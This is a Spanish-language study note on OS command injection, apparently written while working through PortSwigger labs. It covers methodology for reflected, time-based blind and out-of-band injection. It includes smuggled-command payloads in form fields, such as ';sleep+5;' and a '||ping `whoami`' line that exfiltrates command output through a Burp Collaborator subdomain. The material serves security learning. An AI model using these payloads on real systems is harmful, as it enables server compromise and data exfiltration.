---
tags:
  - "#apt"
  - "#HackingWeb"
  - "#vulnerabilidades"
aliases:
  - vulns-web
---
# Definición
- Esta vulnerabilidades nos permiten ejecutar comandos en el sistema de el ordenador del servidor dependiendo del servidor usado ejecutara comandos de Linux  o Windows o Mac
# Impacto
- Compromete la aplicación y el servidor
- Compromete la red y otros recursos
- Obtener una shell reversa y controlar el servidor
# Remediación

# Herramientas
# PoC
Ejecución de comandos en la respuesta checar Linux
![[Pasted image 20260616212756.png]]
![[Pasted image 20260616213246.png]]
Para ver las ciegas notar en tiempo de respuesta, o las fuera de banda registros en burp collaborator
# Metodología
Siempre probar todas las vulnerabilidades que se describen en estas guías dado que siempre que veamos un signo de igual probar diferentes cosas de acuerdo a lo que hace o la lógica que puede haber detrás

- Un servidor es una computadora en internet, la cual utiliza un S.O como Windows o Linux o Mac enumerar propiamente que S.O utiliza el servidor web
- Ver como se manda la información de acuerdo a las acciones que hace la web, por ejemplo si hay un botón que da una lista de ciudades para checar el stock y ver como hace la lógica de programación 
- Siempre probar todas las vulnerabilidades que se describen en estas guías dado que siempre que veamos un signo de igual probar diferentes cosas de acuerdo a lo que hace o la lógica que puede haber detrás
- Para concatenar comandos en una sola línea usar `;` para LINUX ejemplo `productId=1;uname&storeId=2` probar en todos los parámetros `productId=1&storeId=2;uname
- En caso que la ejecución del comando sea ciega la metodología será de la siguiente forma
	- Ejecutar comandos que hagan una pausa o dejar que el sistema se detenga durante unos segundos y ver el tiempo de respuesta de la solicitud, probando cada valor que tenga un valor de signo de igual `(=)` igualmente concatenando comandos con `;` y comandos que pongan en espera la respuesta del servidor como lo es `sleep 5` donde 5 es el numero en segundos, al ser enviado por HTTP tenemos que concatenar como `sleep+5` para que se interprete correctamente, en caso de no funcionar probar otros payloads que se encuentra en https://hackersonlineclub.com/command-injection-cheatsheet/, puede concatenarse un comando de diferentes formas, así como cerrar el comando por si se esta ejecutando algo mas que necesite ser terminado para seguir ejecutando ejemplo `csrf=u7of1Kixon58ZUvU7edpbmx4W9rDjLmF&name=name&email=test%40test.com;sleep+5;&subject=test&message=test` se concatenaron y cerraron comandos con `;`
	- En caso de que se produzca la inyección de comandos de forma `ciega` donde se ejecutara la orden en la aplicación objetivo, PERO se ejecutara en un hilo de ejecución diferente algo como esto
![[Pasted image 20260617101842.png]]
Por lo tanto si se utiliza una orden para retrasar la ejecución de la aplicación usando `sleep` por ejemplo, entonces dicha orden se ejecutara en el nuevo entorno, por lo que el hilo de ejecución se detendrá durante 10 segundos, PERO la aplicación web seguirá funcionando sin problema, y por lo tanto aunque el comando se este ejecutando no habrá forma de verificarlo para ver si efectivamente se ejecuto en el fondo

- En los casos que se acontezca el uso de una inyección ciega pero use hilos y no podamos demostrar que en verdad ocurrió dicha inyección podemos intentar los ataques fuera de banda, necesitamos usar el comando `ping` o `nslookup` para Windows apuntando a un servidor en nuestro control, o en el caso de burp el collaborator, NOTA PROBAR AMBOS COMANDOS
- En la situación que no podamos hacer algo u obtener una shell interactiva, pero queremos tener mas pruebas de que si fuimos capaces de ejecutar comandos o falta información para obtener una shell interactiva, similar a los casos de fuera de banda con la interaccion de burp collaborator, podemos llevarlo mas lejos y no solo ver las interacciones del colaborator, seguimos usando los comandos `ping` o `nslookup` pero editaremos la url a la que nos conectaremos agregando el `comando_que_queremos_ejecutar.nuestro_server.com` como nota tener el comando metido entre estos signos
![[Pasted image 20260617105029.png]]
Entonces ejecutara el primer comando que se ponga entre esas comillas y el resultado se vera reflejado como el subdominio del servidor del collaborator necesitamos las back-quotes el signo que ponemos cerca de la virgulilla `~` y en el teclado espanol el que esta cerca de la ñ son invertidas OJO con esto EJEMPLO
```
email=test%40test.com||ping+`whoami`.rc7xnwrw9407psyvq2gcx2ly9pfg3arz.oastify.com||
```
![[Pasted image 20260617110050.png]]




  
# Comandos
https://hackersonlineclub.com/command-injection-cheatsheet/
```
Para concatenar comandos
;
||
`` ESTOS SON PARA CONCATENAR COMANDOS Y QUE MUESTREN A MODO DE SUBDOMINIO EN EL COLLABORATOR VER EJERCICIO 4

NOTA agregar + ya que se envian por HTTP
EJEMPLO
csrf=jgH8i6jN4ADD0vYaBbpw28n1ME8pJc6H&name=name+&email=test%40test.com||ping+txuz8ycyu6l9aujxb41ei460ur0io9cy.oastify.com||&subject=subject&message=message+test


Comandos para fuera de banda o ciegos
sleep
ping
nslookup
```

# Payloads
https://hackersonlineclub.com/command-injection-cheatsheet/

# Ejercicios
[[1.- OS command injection, simple case]]
[[2.- Blind OS command injection with time delays]]
[[3.- Blind OS command injection with out-of-band interaction]]
[[4.- OS command injection with out-of-band data exfiltration]]

# Referencias
https://portswigger.net/web-security/os-command-injection

https://hackersonlineclub.com/command-injection-cheatsheet/


